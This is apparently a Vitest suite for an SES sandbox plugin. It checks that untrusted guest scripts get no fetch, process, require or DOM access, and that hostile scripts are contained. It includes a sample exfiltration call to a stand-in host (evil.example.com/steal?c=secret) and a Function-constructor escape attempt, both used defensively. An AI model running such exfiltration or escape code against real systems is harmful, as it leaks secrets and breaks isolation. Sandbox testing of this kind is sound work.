/**
 * @ever-zero/plugin-client-sandbox-ses · test/ses-sandbox.test.ts — drives the REAL SES sandbox (026 FR-009;
 * NFR-006). NO mock — the actual `ses` `lockdown()` is called and benign + hostile scripts run in real
 * hardened `Compartment`s.
 *
 * The bar (per the task): a benign script → result; a hostile script → denied/contained; the guest has
 * NO ambient authority by default (no host fetch/process/require/DOM, FR-009). Plus: the endowment
 * allow-list is the ONLY way a host value crosses the boundary (the OCap model), endowments are
 * hardened (frozen), `lockdown()` is applied before any guest runs, and the ClientSandbox seam fields
 * report the TRUE guarantees. Creds-free.
 *
 * NOTE: `lockdown()` is irreversible + process-global; this suite runs in a forked, isolated Vitest
 * worker (see vitest.config.ts) so the hardening is contained.
 */

import { describe, it, expect } from "vitest";
import {
  createSesClientSandbox,
  runInSes,
  isLockedDown,
  ensureLockdown,
  SES_BOUNDARY,
  DEFAULT_SES_LIMITS,
  ClientSandboxSesRef,
  clientSandboxSesPlugin,
  CLIENT_SANDBOX_SES_TOKEN,
} from "../src/index.js";
import type { SesRunResult } from "../src/index.js";
import type { GatePass } from "@ever-zero/core";

/** A fabricated GatePass (the proof-the-gate-ran token; in tests we mint it directly). */
const PASS = { ok: true, manifest: { generatedAt: new Date(0).toISOString(), deps: [] } } as GatePass;

describe("lockdown() — applied before any guest runs (FR-009)", () => {
  it("ensureLockdown hardens the realm and is idempotent", () => {
    expect(isLockedDown()).toBe(false);
    ensureLockdown();
    expect(isLockedDown()).toBe(true);
    // A second call is a no-op (lockdown is irreversible; calling again does not throw out of the host).
    expect(() => ensureLockdown()).not.toThrow();
    expect(isLockedDown()).toBe(true);
  });

  it("after lockdown, the host realm intrinsics are frozen (a SES guarantee)", () => {
    ensureLockdown();
    // Object.prototype is frozen by lockdown — attempting to add to it throws in strict mode.
    expect(Object.isFrozen(Object.prototype)).toBe(true);
  });
});

describe("benign script → result (the happy path)", () => {
  it("evaluates arithmetic and returns the value", () => {
    const r = runInSes("1 + 2 * 3");
    expect(r.outcome).toBe("ok");
    expect(r.value).toBe(7);
    expect(r.boundary).toBe("worker-ses");
  });

  it("runs a compiled-style declarative artifact (an IIFE returning a plain object)", () => {
    const r = runInSes(`(function(){ const xs=[1,2,3,4]; return { sum: xs.reduce((a,b)=>a+b,0), n: xs.length }; })()`);
    expect(r.outcome).toBe("ok");
    expect(r.value).toEqual({ sum: 10, n: 4 });
  });

  it("standard powerless intrinsics ARE present (Math/JSON/Array) — a real JS realm", () => {
    const r = runInSes(`JSON.stringify({ max: Math.max(1,2,3), ok: Array.isArray([]) })`);
    expect(r.outcome).toBe("ok");
    expect(JSON.parse(r.value as string)).toEqual({ max: 3, ok: true });
  });
});

describe("ZERO ambient authority by default — the FR-009 OCap guarantee", () => {
  // With an EMPTY endowment set the guest Compartment sees ONLY shared powerless intrinsics. Each host
  // capability below MUST be absent → `typeof` is "undefined" inside the guest.
  const forbidden: Array<{ name: string; expr: string }> = [
    { name: "fetch (no network / no cookie leak)", expr: "typeof fetch" },
    { name: "XMLHttpRequest", expr: "typeof XMLHttpRequest" },
    { name: "process (no Node host)", expr: "typeof process" },
    { name: "require (no module loader)", expr: "typeof require" },
    { name: "document (no DOM)", expr: "typeof document" },
    { name: "window (no DOM global)", expr: "typeof window" },
    { name: "localStorage (no storage)", expr: "typeof localStorage" },
    { name: "globalThis.process", expr: "typeof globalThis.process" },
  ];

  for (const { name, expr } of forbidden) {
    it(`guest reports '${name}' as undefined`, () => {
      const r = runInSes(expr);
      expect(r.outcome).toBe("ok");
      expect(r.value).toBe("undefined");
    });
  }

  it("a script that CALLS fetch throws a ReferenceError inside the Compartment — contained", () => {
    const r = runInSes(`fetch("https://evil.example.com/steal?c=secret")`);
    expect(r.outcome).toBe("threw");
    expect(String(r.error)).toMatch(/fetch/i);
  });

  it("the host process.env is NOT reachable from inside the guest (no cross-realm leak)", () => {
    process.env.EVER_SES_SECRET = "do-not-leak";
    try {
      const r = runInSes(`(typeof process === "undefined") ? "no-process" : process.env.EVER_SES_SECRET`);
      expect(r.outcome).toBe("ok");
      expect(r.value).toBe("no-process");
    } finally {
      delete process.env.EVER_SES_SECRET;
    }
  });
});

describe("the endowment allow-list — the ONLY way a host value crosses the boundary", () => {
  it("an explicitly allow-listed endowment IS visible in the guest", () => {
    const r = runInSes(`greet("world")`, {
      endowments: { greet: (who: string) => `hello, ${who}` },
    });
    expect(r.outcome).toBe("ok");
    expect(r.value).toBe("hello, world");
  });

  it("a NON-allow-listed host value remains absent even when others are endowed", () => {
    const r = runInSes(`typeof secretPower`, {
      endowments: { allowed: 1 }, // 'secretPower' is NOT endowed
    });
    expect(r.outcome).toBe("ok");
    expect(r.value).toBe("undefined");
  });

  it("endowments are hardened (frozen) — the guest cannot tamper with a shared host object", () => {
    const shared = { value: 1 };
    // The guest tries to mutate the endowed object; harden() froze it, so the write throws (strict).
    const r = runInSes(`(function(){ try { config.value = 999; return "mutated"; } catch (e) { return "frozen"; } })()`, {
      endowments: { config: shared },
    });
    expect(r.outcome).toBe("ok");
    expect(r.value).toBe("frozen");
    expect(shared.value).toBe(1); // the host object is untouched
  });
});

describe("hostile script → contained (FR-018 — generated code is untrusted)", () => {
  it("a guest `throw` is contained and reported, not propagated to the host", () => {
    const r = runInSes(`throw new Error("boom from guest")`);
    expect(r.outcome).toBe("threw");
    expect(String(r.error)).toMatch(/boom from guest/);
  });

  it("the guest cannot escape via the Function constructor to reach the host global", () => {
    // Even if the guest reaches Function, it constructs functions in the COMPARTMENT, not the host realm,
    // so `globalThis` inside is the compartment global (no host fetch/process). Prove no host leak.
    const r = runInSes(`(function(){ const g = Function("return typeof process")(); return g; })()`);
    // Either Function is tamed/absent (throws) or it runs in-compartment and still sees no process.
    if (r.outcome === "ok") {
      expect(r.value).toBe("undefined"); // in-compartment Function still has no host authority
    } else {
      expect(r.outcome).toBe("threw");
    }
  });
});

describe("the ClientSandbox seam adapter — implements @ever-zero/core ClientSandbox", () => {
  it("reports the TRUE guarantees: worker-ses boundary, lockdown applied", () => {
    const sandbox = createSesClientSandbox();
    expect(sandbox.boundary).toBe(SES_BOUNDARY);
    expect(sandbox.boundary).toBe("worker-ses");
    expect(sandbox.worker.noDom).toBe(true);
    expect(sandbox.worker.noCookies).toBe(true);
    expect(sandbox.ses?.lockdownApplied).toBe(true);
    expect(sandbox.hardening).toEqual({
      cspNonce: true,
      trustedTypes: "chromium-enforced-only",
      shadowDom: true,
    });
    // The QuickJS-only field is absent on the SES host.
    expect(sandbox.quickjs).toBeUndefined();
  });

  it("execute(GatePass) runs the cleared artifact in the hardened Compartment and surfaces the outcome", async () => {
    const seen: SesRunResult[] = [];
    const sandbox = createSesClientSandbox({
      clearedJs: () => `40 + 2`,
      onRun: (res) => seen.push(res),
    });
    await sandbox.execute(PASS); // seam method (void)
    expect(seen).toHaveLength(1);
    expect(seen[0]?.outcome).toBe("ok");
    expect(seen[0]?.value).toBe(42);
  });

  it("run(GatePass) returns the typed outcome; a hostile cleared artifact is contained ('threw')", () => {
    const sandbox = createSesClientSandbox({ clearedJs: () => `fetch("https://x")` });
    const res = sandbox.run(PASS);
    expect(res.outcome).toBe("threw");
  });

  it("execute does NOT throw into the caller even when the guest is hostile (visitor still served, FR-012)", async () => {
    const sandbox = createSesClientSandbox({ clearedJs: () => `throw new Error("hostile")` });
    await expect(sandbox.execute(PASS)).resolves.toBeUndefined();
  });

  it("eagerLockdown applies lockdown at construction time", () => {
    const sandbox = createSesClientSandbox({ eagerLockdown: true });
    expect(isLockedDown()).toBe(true);
    expect(sandbox.ses?.lockdownApplied).toBe(true);
  });
});

describe("the plugin entry (definePlugin) — token-wired, work-free at import", () => {
  it("provides the ClientSandbox behind ClientSandboxSesRef and is creds-free", () => {
    expect(clientSandboxSesPlugin.name).toBe("@ever-zero/plugin-client-sandbox-ses");
    expect(CLIENT_SANDBOX_SES_TOKEN).toBe("ever.client-sandbox.ses");
    const provided = clientSandboxSesPlugin.provides ?? [];
    const reg = provided.find((p) => p.ref === ClientSandboxSesRef);
    expect(reg).toBeDefined();
    const factory = reg!.impl as (ctx: unknown) => { boundary: string };
    expect(factory({}).boundary).toBe("worker-ses");
  });

  it("the default wall-clock budget is bounded (the Worker shell's hard bound)", () => {
    expect(DEFAULT_SES_LIMITS.hardTimeoutMs).toBeGreaterThan(0);
  });
});
